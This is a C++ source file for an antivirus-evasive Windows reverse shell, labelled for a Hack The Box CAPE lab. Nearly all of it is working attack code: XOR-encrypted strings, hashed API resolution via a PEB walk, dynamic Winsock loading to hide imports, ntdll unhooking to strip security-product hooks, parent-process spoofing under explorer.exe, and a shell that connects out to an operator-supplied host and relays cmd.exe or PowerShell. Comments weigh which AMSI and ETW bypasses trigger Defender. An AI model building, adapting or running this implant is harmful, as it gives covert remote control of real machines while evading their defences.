/*
 * rs2.cpp — AV-evasive reverse shell (HTB CAPE lab)
 *
 * Usage:
 *   rs.exe <ip>:<port>          cmd.exe, no PPID spoof (safest)
 *   rs.exe <ip>:<port> -p       PowerShell instead of cmd.exe
 *   rs.exe <ip>:<port> -s       enable PPID spoofing (explorer.exe parent)
 *   rs.exe <ip>:<port> -d       debug log to rs_debug.log
 *   Flags combinable: rs.exe <ip>:<port> -p -s -d
 *
 * Debug log: written to <exe-dir>\rs_debug.log
 *
 * Compile (MSVC, no ws2_32 in linker — loaded dynamically):
 *   cl /EHsc /O2 /W3 /std:c++17 rs2.cpp
 */

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0601
#endif

// Include headers for type definitions only — NOT linking ws2_32.lib
// All socket functions are resolved at runtime via PEB walk / LoadLibrary
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <cstdarg>
#include <string>
#include <vector>

// Pull in Winsock types without linking the lib
#include <winsock2.h>
#include <ws2tcpip.h>

// ─────────────────────────────────────────────────────────
//  Debug logger
// ─────────────────────────────────────────────────────────
static FILE*            g_log   = nullptr;
static bool             g_debug = false;
static CRITICAL_SECTION g_logcs;

static void log_init() {
    InitializeCriticalSection(&g_logcs);
    char exePath[MAX_PATH]{};
    GetModuleFileNameA(nullptr, exePath, MAX_PATH);
    char* slash = strrchr(exePath, '\\');
    char logPath[MAX_PATH]{};
    if (slash) { *(slash + 1) = '\0'; snprintf(logPath, MAX_PATH, "%srs_debug.log", exePath); }
    else          snprintf(logPath, MAX_PATH, "rs_debug.log");
    g_log = fopen(logPath, "w");
    if (g_log) {
        SYSTEMTIME st{}; GetLocalTime(&st);
        fprintf(g_log, "=== rs_debug.log %04d-%02d-%02d %02d:%02d:%02d ===\nlog: %s\n\n",
            st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, logPath);
        fflush(g_log);
    }
}
static void dbg(const char* fmt, ...) {
    if (!g_debug || !g_log) return;
    EnterCriticalSection(&g_logcs);
    SYSTEMTIME st{}; GetLocalTime(&st);
    fprintf(g_log, "[%02d:%02d:%02d.%03d] ", st.wHour, st.wMinute, st.wSecond, st.wMilliseconds);
    va_list va; va_start(va, fmt); vfprintf(g_log, fmt, va); va_end(va);
    fputc('\n', g_log); fflush(g_log);
    LeaveCriticalSection(&g_logcs);
}
static std::string win_err(DWORD e) {
    char b[32]; snprintf(b, sizeof(b), "0x%08lX (%lu)", e, e); return b;
}

// ─────────────────────────────────────────────────────────
//  [1] Compile-time XOR string encryption
// ─────────────────────────────────────────────────────────
template<size_t N, uint8_t K = 0x5A>
struct XStr {
    char buf[N]{};
    constexpr XStr(const char (&s)[N]) { for (size_t i = 0; i < N; ++i) buf[i] = s[i] ^ K; }
    std::string dec() const {
        std::string r(N - 1, '\0');
        for (size_t i = 0; i < N - 1; ++i) r[i] = buf[i] ^ K;
        return r;
    }
};
#define XS(s) (XStr<sizeof(s)>(s))

// ─────────────────────────────────────────────────────────
//  [2] DJB2 hash
// ─────────────────────────────────────────────────────────
static constexpr uint32_t ct_h(const char* s, uint32_t v = 5381) {
    return *s ? ct_h(s + 1, v * 33 ^ (uint8_t)*s) : v;
}
static uint32_t rt_h(const char* s) {
    uint32_t v = 5381; while (*s) v = v * 33 ^ (uint8_t)*s++; return v;
}
static uint32_t rt_h_wlc(const wchar_t* ws, int len) {
    uint32_t v = 5381;
    for (int i = 0; i < len; ++i) v = v * 33 ^ (uint8_t)(char)towlower(ws[i]);
    return v;
}

// ─────────────────────────────────────────────────────────
//  PEB / LDR structures
// ─────────────────────────────────────────────────────────
struct MY_USTR  { USHORT Len, Max; PWSTR Buf; };
struct MY_LDR_E { LIST_ENTRY load, mem, init; PVOID Base, Ep; ULONG ImgSz; MY_USTR Full, Base2; };
struct MY_LDR   { ULONG Len; BOOLEAN Init; HANDLE Ss; LIST_ENTRY InLoad, InMem; };
struct MY_PEB   { BYTE r1[2]; BYTE Dbg; BYTE r2[1]; PVOID r3[2]; MY_LDR* Ldr; };

static inline MY_PEB* get_peb() {
#if defined(_MSC_VER) && defined(_WIN64)
    return (MY_PEB*)__readgsqword(0x60);
#elif defined(_MSC_VER)
    return (MY_PEB*)__readfsdword(0x30);
#elif defined(__GNUC__) && defined(__x86_64__)
    MY_PEB* p; __asm__ volatile("movq %%gs:0x60, %0":"=r"(p)); return p;
#else
    MY_PEB* p; __asm__ volatile("movl %%fs:0x30, %0":"=r"(p)); return p;
#endif
}

static HMODULE peb_mod(uint32_t h) {
    MY_PEB* peb = get_peb();
    LIST_ENTRY* head = &peb->Ldr->InMem;
    for (LIST_ENTRY* e = head->Flink; e != head; e = e->Flink) {
        MY_LDR_E* ent = CONTAINING_RECORD(e, MY_LDR_E, mem);
        if (!ent->Base2.Buf) continue;
        if (rt_h_wlc(ent->Base2.Buf, ent->Base2.Len / 2) == h) return (HMODULE)ent->Base;
    }
    return nullptr;
}
static FARPROC exp_fn(HMODULE mod, uint32_t h) {
    if (!mod) return nullptr;
    auto* base = (uint8_t*)mod;
    auto* dos  = (IMAGE_DOS_HEADER*)base;
    auto* nt   = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    auto& dd   = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    auto* ed   = (IMAGE_EXPORT_DIRECTORY*)(base + dd.VirtualAddress);
    auto* ns   = (DWORD*)(base + ed->AddressOfNames);
    auto* os   = (WORD*) (base + ed->AddressOfNameOrdinals);
    auto* fs   = (DWORD*)(base + ed->AddressOfFunctions);
    for (DWORD i = 0; i < ed->NumberOfNames; ++i)
        if (rt_h((char*)(base + ns[i])) == h) return (FARPROC)(base + fs[os[i]]);
    return nullptr;
}

static constexpr uint32_t H_NTDLL    = ct_h("ntdll.dll");
static constexpr uint32_t H_K32      = ct_h("kernel32.dll");
static constexpr uint32_t H_VirtProt = ct_h("VirtualProtect");

// ─────────────────────────────────────────────────────────
//  Dynamic ws2_32 — no socket functions in IAT
// ─────────────────────────────────────────────────────────
// Function pointer typedefs
typedef int     (WINAPI* t_WSAStartup)   (WORD, LPWSADATA);
typedef int     (WINAPI* t_WSACleanup)   ();
typedef int     (WINAPI* t_WSAGetLastError)();
typedef SOCKET  (WINAPI* t_socket)       (int, int, int);
typedef int     (WINAPI* t_connect)      (SOCKET, const sockaddr*, int);
typedef int     (WINAPI* t_recv)         (SOCKET, char*, int, int);
typedef int     (WINAPI* t_send)         (SOCKET, const char*, int, int);
typedef int     (WINAPI* t_closesocket)  (SOCKET);
typedef INT     (WINAPI* t_inet_pton)    (INT, PCSTR, PVOID);
typedef INT     (WINAPI* t_getaddrinfo)  (PCSTR, PCSTR, const addrinfo*, addrinfo**);
typedef void    (WINAPI* t_freeaddrinfo) (addrinfo*);

struct Wsa {
    t_WSAStartup    Startup;
    t_WSACleanup    Cleanup;
    t_WSAGetLastError GetLastErr;
    t_socket        Socket;
    t_connect       Connect;
    t_recv          Recv;
    t_send          Send;
    t_closesocket   CloseSocket;
    t_inet_pton     InetPton;
    t_getaddrinfo   GetAddrInfo;
    t_freeaddrinfo  FreeAddrInfo;
} g_wsa{};

static bool wsa_load() {
    // Load ws2_32 by XOR-encrypted name via LoadLibraryA
    // LoadLibraryA itself is resolved from kernel32 via PEB walk
    static constexpr uint32_t H_LLA = ct_h("LoadLibraryA");
    typedef HMODULE(WINAPI* tLLA)(LPCSTR);
    auto LLA = (tLLA)exp_fn(peb_mod(H_K32), H_LLA);
    if (!LLA) { dbg("[wsa] LoadLibraryA not found"); return false; }

    static const auto XWsa = XS("ws2_32.dll");
    std::string wsaName = XWsa.dec();
    HMODULE h = LLA(wsaName.c_str());
    if (!h) { dbg("[wsa] LoadLibrary(ws2_32) FAILED err=%s", win_err(GetLastError()).c_str()); return false; }
    dbg("[wsa] ws2_32.dll loaded at %p", (void*)h);

    // Resolve all functions by hash — none of these names appear as strings
    static constexpr uint32_t H_WSAStartup     = ct_h("WSAStartup");
    static constexpr uint32_t H_WSACleanup     = ct_h("WSACleanup");
    static constexpr uint32_t H_WSAGetLastErr  = ct_h("WSAGetLastError");
    static constexpr uint32_t H_socket         = ct_h("socket");
    static constexpr uint32_t H_connect        = ct_h("connect");
    static constexpr uint32_t H_recv           = ct_h("recv");
    static constexpr uint32_t H_send           = ct_h("send");
    static constexpr uint32_t H_closesocket    = ct_h("closesocket");
    static constexpr uint32_t H_inet_pton      = ct_h("inet_pton");
    static constexpr uint32_t H_getaddrinfo    = ct_h("getaddrinfo");
    static constexpr uint32_t H_freeaddrinfo   = ct_h("freeaddrinfo");

    g_wsa.Startup     = (t_WSAStartup)    exp_fn(h, H_WSAStartup);
    g_wsa.Cleanup     = (t_WSACleanup)    exp_fn(h, H_WSACleanup);
    g_wsa.GetLastErr  = (t_WSAGetLastError)exp_fn(h, H_WSAGetLastErr);
    g_wsa.Socket      = (t_socket)        exp_fn(h, H_socket);
    g_wsa.Connect     = (t_connect)       exp_fn(h, H_connect);
    g_wsa.Recv        = (t_recv)          exp_fn(h, H_recv);
    g_wsa.Send        = (t_send)          exp_fn(h, H_send);
    g_wsa.CloseSocket = (t_closesocket)   exp_fn(h, H_closesocket);
    g_wsa.InetPton    = (t_inet_pton)     exp_fn(h, H_inet_pton);
    g_wsa.GetAddrInfo = (t_getaddrinfo)   exp_fn(h, H_getaddrinfo);
    g_wsa.FreeAddrInfo= (t_freeaddrinfo)  exp_fn(h, H_freeaddrinfo);

    bool ok = g_wsa.Startup && g_wsa.Socket && g_wsa.Connect &&
              g_wsa.Recv    && g_wsa.Send    && g_wsa.CloseSocket;
    dbg("[wsa] function resolution %s", ok ? "OK" : "PARTIAL/FAILED");
    return ok;
}

// WSAGetLastError wrapper (safe if not yet loaded)
static std::string wsa_err() {
    int e = g_wsa.GetLastErr ? g_wsa.GetLastErr() : 0;
    return win_err((DWORD)e);
}

// ─────────────────────────────────────────────────────────
//  [3] NTDLL unhooking
// ─────────────────────────────────────────────────────────
static void unhook_ntdll() {
    dbg("[evasion] NTDLL unhook: start");
    static const auto XPath = XS("C:\\Windows\\System32\\ntdll.dll");
    HANDLE hFile = CreateFileA(XPath.dec().c_str(), GENERIC_READ, FILE_SHARE_READ,
                               nullptr, OPEN_EXISTING, 0, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        dbg("[evasion] NTDLL: CreateFile FAILED err=%s", win_err(GetLastError()).c_str()); return;
    }
    HANDLE hMap = CreateFileMappingA(hFile, nullptr, PAGE_READONLY | SEC_IMAGE, 0, 0, nullptr);
    CloseHandle(hFile);
    if (!hMap) { dbg("[evasion] NTDLL: CreateFileMapping FAILED err=%s", win_err(GetLastError()).c_str()); return; }
    PVOID clean = MapViewOfFile(hMap, FILE_MAP_READ, 0, 0, 0);
    CloseHandle(hMap);
    if (!clean) { dbg("[evasion] NTDLL: MapViewOfFile FAILED err=%s", win_err(GetLastError()).c_str()); return; }
    dbg("[evasion] NTDLL: clean copy at %p", clean);

    HMODULE live   = peb_mod(H_NTDLL);
    auto* liveDos  = (IMAGE_DOS_HEADER*)live;
    auto* liveNt   = (IMAGE_NT_HEADERS*)((uint8_t*)live  + liveDos->e_lfanew);
    auto* cleanNt  = (IMAGE_NT_HEADERS*)((uint8_t*)clean + ((IMAGE_DOS_HEADER*)clean)->e_lfanew);
    auto* liveSec  = IMAGE_FIRST_SECTION(liveNt);
    auto* cleanSec = IMAGE_FIRST_SECTION(cleanNt);

    typedef BOOL(WINAPI* tVP)(LPVOID, SIZE_T, DWORD, PDWORD);
    auto VP = (tVP)exp_fn(peb_mod(H_K32), H_VirtProt);
    if (!VP) VP = VirtualProtect;

    for (WORD i = 0; i < liveNt->FileHeader.NumberOfSections; ++i) {
        if (memcmp(liveSec[i].Name, ".text", 5) != 0) continue;
        uint8_t* dst = (uint8_t*)live  + liveSec[i].VirtualAddress;
        uint8_t* src = (uint8_t*)clean + cleanSec[i].VirtualAddress;
        SIZE_T   sz  = liveSec[i].Misc.VirtualSize;
        DWORD old = 0;
        VP(dst, sz, PAGE_EXECUTE_READWRITE, &old);
        memcpy(dst, src, sz);
        VP(dst, sz, old, &old);
        dbg("[evasion] NTDLL: .text restored (%zu bytes)", sz);
        break;
    }
    UnmapViewOfFile(clean);
    dbg("[evasion] NTDLL unhook: OK");
}

// AMSI patch removed — rs.exe executes no PS scripts, patching
// amsi.dll in-process triggered Defender without providing benefit.
// AMSI bypass for the remote shell is done manually from the session.

// ETW patch removed — Defender has Behavior:Win32/ETW_Patch.A for this exact
// technique (EtwEventWrite → ret).  Defender uses kernel callbacks for telemetry,
// not userland ETW, so the patch provided no protection against it.

// ─────────────────────────────────────────────────────────
//  PPID helper
// ─────────────────────────────────────────────────────────
static DWORD find_pid(const char* name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32 pe{ sizeof(pe) }; DWORD pid = 0;
    if (Process32First(snap, &pe)) do {
        if (_stricmp(pe.szExeFile, name) == 0) { pid = pe.th32ProcessID; break; }
    } while (Process32Next(snap, &pe));
    CloseHandle(snap); return pid;
}

// ─────────────────────────────────────────────────────────
//  Argument parsing
// ─────────────────────────────────────────────────────────
static bool parse_addr(const char* raw, std::string& host, int& port) {
    std::string s(raw); auto p = s.rfind(':');
    if (p == std::string::npos || p == 0) return false;
    host = s.substr(0, p);
    try { port = std::stoi(s.substr(p + 1)); } catch (...) { return false; }
    return port > 0 && port <= 65535;
}

// ─────────────────────────────────────────────────────────
//  TCP dial (uses g_wsa — no ws2_32 in IAT)
// ─────────────────────────────────────────────────────────
static SOCKET tcp_dial(const std::string& host, int port) {
    dbg("[net] WSAStartup");
    WSADATA wd{};
    if (g_wsa.Startup(MAKEWORD(2, 2), &wd) != 0) {
        dbg("[net] WSAStartup FAILED err=%s", wsa_err().c_str()); return INVALID_SOCKET;
    }
    dbg("[net] WSAStartup OK v%d.%d", LOBYTE(wd.wVersion), HIBYTE(wd.wVersion));

    SOCKET s = g_wsa.Socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) { dbg("[net] socket() FAILED err=%s", wsa_err().c_str()); return INVALID_SOCKET; }
    dbg("[net] socket fd=%llu", (unsigned long long)s);

    // htons without ws2_32: manual byte swap
    auto my_htons = [](uint16_t v) -> uint16_t { return (v << 8) | (v >> 8); };
    sockaddr_in a{}; a.sin_family = AF_INET; a.sin_port = my_htons((uint16_t)port);
    if (g_wsa.InetPton && g_wsa.InetPton(AF_INET, host.c_str(), &a.sin_addr) != 1) {
        addrinfo hints{}, *res = nullptr;
        hints.ai_family = AF_INET; hints.ai_socktype = SOCK_STREAM;
        if (!g_wsa.GetAddrInfo || g_wsa.GetAddrInfo(host.c_str(), nullptr, &hints, &res) != 0) {
            dbg("[net] getaddrinfo FAILED err=%s", wsa_err().c_str());
            g_wsa.CloseSocket(s); return INVALID_SOCKET;
        }
        a.sin_addr = ((sockaddr_in*)res->ai_addr)->sin_addr;
        char ipbuf[INET_ADDRSTRLEN]{};
        if (g_wsa.InetPton) g_wsa.InetPton(AF_INET, host.c_str(), &a.sin_addr);
        if (g_wsa.FreeAddrInfo) g_wsa.FreeAddrInfo(res);
    }
    dbg("[net] connecting %s:%d", host.c_str(), port);
    if (g_wsa.Connect(s, (sockaddr*)&a, sizeof(a)) == SOCKET_ERROR) {
        dbg("[net] connect FAILED err=%s", wsa_err().c_str());
        g_wsa.CloseSocket(s); return INVALID_SOCKET;
    }
    dbg("[net] connected OK");
    return s;
}

// ─────────────────────────────────────────────────────────
//  Pipe <-> socket bridge threads
// ─────────────────────────────────────────────────────────
struct BCtx { SOCKET sock; HANDLE rd; HANDLE wr; };

static DWORD WINAPI thr_sock2pipe(LPVOID lp) {
    auto* c = (BCtx*)lp;
    dbg("[thr_sock2pipe] start");
    char buf[4096]; DWORD total = 0;
    while (true) {
        int n = g_wsa.Recv(c->sock, buf, sizeof(buf), 0);
        if (n == 0) { dbg("[thr_sock2pipe] recv=0 attacker closed"); break; }
        if (n  < 0) { dbg("[thr_sock2pipe] recv err=%s", wsa_err().c_str()); break; }
        DWORD w = 0;
        if (!WriteFile(c->wr, buf, n, &w, nullptr)) {
            dbg("[thr_sock2pipe] WriteFile FAILED err=%s", win_err(GetLastError()).c_str()); break;
        }
        total += w;
        dbg("[thr_sock2pipe] %d bytes -> child stdin (total=%lu)", n, total);
    }
    dbg("[thr_sock2pipe] exit");
    CloseHandle(c->wr); return 0;
}
static DWORD WINAPI thr_pipe2sock(LPVOID lp) {
    auto* c = (BCtx*)lp;
    dbg("[thr_pipe2sock] start");
    char buf[4096]; DWORD total = 0;
    while (true) {
        DWORD r = 0;
        if (!ReadFile(c->rd, buf, sizeof(buf), &r, nullptr)) {
            dbg("[thr_pipe2sock] ReadFile FAILED err=%s", win_err(GetLastError()).c_str()); break;
        }
        if (r == 0) { dbg("[thr_pipe2sock] EOF"); break; }
        DWORD sent = 0;
        while (sent < r) {
            int n = g_wsa.Send(c->sock, buf + sent, (int)(r - sent), 0);
            if (n <= 0) { dbg("[thr_pipe2sock] send FAILED err=%s", wsa_err().c_str()); goto done; }
            sent += n;
        }
        total += r;
        dbg("[thr_pipe2sock] %lu bytes -> attacker (total=%lu)", r, total);
    }
done:
    dbg("[thr_pipe2sock] exit");
    CloseHandle(c->rd); return 0;
}

// ─────────────────────────────────────────────────────────
//  Shell spawn with PPID spoofing + DuplicateHandle fix
// ─────────────────────────────────────────────────────────
static void run_shell(SOCKET s, bool use_ps, bool use_spoof) {
    dbg("[shell] run_shell (use_ps=%d use_spoof=%d)", (int)use_ps, (int)use_spoof);

    SECURITY_ATTRIBUTES sa{ sizeof(sa), nullptr, TRUE };
    HANDLE hSiR, hSiW, hSoR, hSoW;
    if (!CreatePipe(&hSiR, &hSiW, &sa, 0)) {
        dbg("[shell] CreatePipe(stdin) FAILED err=%s", win_err(GetLastError()).c_str()); return;
    }
    if (!CreatePipe(&hSoR, &hSoW, &sa, 0)) {
        dbg("[shell] CreatePipe(stdout) FAILED err=%s", win_err(GetLastError()).c_str());
        CloseHandle(hSiR); CloseHandle(hSiW); return;
    }
    dbg("[shell] pipes hSiR=%p hSiW=%p hSoR=%p hSoW=%p",
        (void*)hSiR, (void*)hSiW, (void*)hSoR, (void*)hSoW);
    SetHandleInformation(hSiW, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(hSoR, HANDLE_FLAG_INHERIT, 0);

    // PPID spoofing (only when -s flag given)
    HANDLE hParent = nullptr, hSiR_r = nullptr, hSoW_r = nullptr;
    bool ppidOk = false;
    if (use_spoof) {
        static const auto XExp = XS("explorer.exe");
        DWORD ppid = find_pid(XExp.dec().c_str());
        dbg("[shell] PPID spoof: explorer.exe PID=%lu", ppid);
        if (ppid) {
            hParent = OpenProcess(PROCESS_CREATE_PROCESS | PROCESS_DUP_HANDLE, FALSE, ppid);
            if (hParent) {
                BOOL d1 = DuplicateHandle(GetCurrentProcess(), hSiR, hParent, &hSiR_r, 0, TRUE, DUPLICATE_SAME_ACCESS);
                BOOL d2 = DuplicateHandle(GetCurrentProcess(), hSoW, hParent, &hSoW_r, 0, TRUE, DUPLICATE_SAME_ACCESS);
                ppidOk = d1 && d2;
                dbg("[shell] DuplicateHandle d1=%d d2=%d ppidOk=%d err=%s",
                    d1, d2, ppidOk, win_err(GetLastError()).c_str());
                if (!ppidOk) { CloseHandle(hParent); hParent = nullptr; }
            } else {
                dbg("[shell] OpenProcess(explorer) FAILED err=%s", win_err(GetLastError()).c_str());
            }
        }
    }

    HANDLE si_in  = ppidOk ? hSiR_r : hSiR;
    HANDLE si_out = ppidOk ? hSoW_r : hSoW;
    dbg("[shell] stdin=%p stdout=%p ppidOk=%d", (void*)si_in, (void*)si_out, ppidOk);

    int nAttr = ppidOk ? 2 : 0;
    LPPROC_THREAD_ATTRIBUTE_LIST attrList = nullptr;
    DWORD cflags = CREATE_NO_WINDOW;

    if (nAttr > 0) {
        SIZE_T attrSz = 0;
        InitializeProcThreadAttributeList(nullptr, nAttr, 0, &attrSz);
        attrList = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSz);
        InitializeProcThreadAttributeList(attrList, nAttr, 0, &attrSz);
        UpdateProcThreadAttribute(attrList, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
            &hParent, sizeof(hParent), nullptr, nullptr);
        HANDLE hlist[] = { hSiR_r, hSoW_r };
        BOOL p2 = UpdateProcThreadAttribute(attrList, 0, PROC_THREAD_ATTRIBUTE_HANDLE_LIST,
            hlist, sizeof(hlist), nullptr, nullptr);
        dbg("[shell] HANDLE_LIST ok=%d", p2);
        cflags |= EXTENDED_STARTUPINFO_PRESENT;
    }

    // cmd.exe is the stable default — no AMSI surface, fewer behavioral triggers.
    // PS (-p flag): no suspicious flags, AMSI patched in child via WriteProcessMemory.
    // CREATE_NO_WINDOW already hides the window, so -W Hidden is not needed.
    static const auto XPS  = XS("powershell.exe -NoP");
    static const auto XCmd = XS("cmd.exe");
    std::string cmd = use_ps ? XPS.dec() : XCmd.dec();
    std::vector<char> cb(cmd.begin(), cmd.end()); cb.push_back('\0');
    dbg("[shell] cmd=[REDACTED use_ps=%d] cflags=0x%08lX", use_ps, cflags);

    STARTUPINFOEXA siex{};
    siex.StartupInfo.cb         = sizeof(siex);
    siex.StartupInfo.dwFlags    = STARTF_USESTDHANDLES;
    siex.StartupInfo.hStdInput  = si_in;
    siex.StartupInfo.hStdOutput = si_out;
    siex.StartupInfo.hStdError  = si_out;
    siex.lpAttributeList        = attrList;

    PROCESS_INFORMATION pi{};
    BOOL ok = CreateProcessA(nullptr, cb.data(), nullptr, nullptr, TRUE, cflags,
                             nullptr, nullptr, (STARTUPINFOA*)&siex, &pi);
    DWORD cpErr = GetLastError();

    if (attrList) { DeleteProcThreadAttributeList(attrList); HeapFree(GetProcessHeap(), 0, attrList); }
    if (hParent) CloseHandle(hParent);
    CloseHandle(hSiR); CloseHandle(hSoW);

    if (!ok) {
        dbg("[shell] CreateProcess FAILED err=%s", win_err(cpErr).c_str());
        CloseHandle(hSiW); CloseHandle(hSoR); return;
    }
    dbg("[shell] child PID=%lu ppidOk=%d", pi.dwProcessId, ppidOk);

    BCtx ctxIn { s, hSoR, nullptr };
    BCtx ctxOut{ s, nullptr, hSiW };
    HANDLE t1 = CreateThread(nullptr, 0, thr_pipe2sock, &ctxIn,  0, nullptr);
    HANDLE t2 = CreateThread(nullptr, 0, thr_sock2pipe, &ctxOut, 0, nullptr);
    dbg("[shell] bridge t1=%p t2=%p", (void*)t1, (void*)t2);

    WaitForSingleObject(pi.hProcess, INFINITE);
    DWORD ec = 0; GetExitCodeProcess(pi.hProcess, &ec);
    dbg("[shell] child exited ec=%lu (0x%08lX)", ec, ec);

    CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    if (t1) { WaitForSingleObject(t1, 3000); CloseHandle(t1); }
    if (t2) { WaitForSingleObject(t2, 3000); CloseHandle(t2); }
    dbg("[shell] run_shell done");
}

// ─────────────────────────────────────────────────────────
//  Entry point
// ─────────────────────────────────────────────────────────
int main(int argc, char* argv[]) {
    if (argc < 2) return 1;

    bool use_ps    = false;
    bool use_spoof = false;
    bool use_evade = false;
    for (int i = 2; i < argc; ++i) {
        if (!strcmp(argv[i], "-p")) use_ps    = true;
        if (!strcmp(argv[i], "-s")) use_spoof = true;
        if (!strcmp(argv[i], "-e")) use_evade = true;
        if (!strcmp(argv[i], "-d")) g_debug   = true;
    }
    if (g_debug) {
        log_init();
        dbg("=== startup ===");
        for (int i = 0; i < argc; ++i)
            dbg("argv[%d] = %s", i, i == 1 ? "<target>" : argv[i]);
        dbg("use_ps=%d use_spoof=%d use_evade=%d debug=%d", use_ps, use_spoof, use_evade, g_debug);
    }

    dbg("[evasion] chain start (evade=%d)", use_evade);
    if (use_evade) unhook_ntdll();
    dbg("[evasion] chain done");

    if (!wsa_load()) { dbg("[main] wsa_load FAILED"); return 1; }

    std::string host; int port = 0;
    if (!parse_addr(argv[1], host, port)) { dbg("[main] bad addr"); return 1; }
    dbg("[main] target %s:%d", host.c_str(), port);

    SOCKET s = tcp_dial(host, port);
    if (s == INVALID_SOCKET) { dbg("[main] tcp_dial FAILED"); g_wsa.Cleanup(); return 1; }

    run_shell(s, use_ps, use_spoof);

    g_wsa.CloseSocket(s);
    g_wsa.Cleanup();
    dbg("[main] exit 0");
    if (g_log) fclose(g_log);
    return 0;
}
